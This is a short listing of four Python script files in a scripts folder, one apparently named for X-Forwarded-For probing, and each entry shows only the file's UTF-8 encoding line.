- `scripts/cdpx.py` — -*- coding: utf-8 -*-
- `scripts/extract_base_routes.py` — -*- coding: utf-8 -*-
- `scripts/merge_4channels.py` — -*- coding: utf-8 -*-
- `scripts/xff_probe.py` — -*- coding: utf-8 -*-
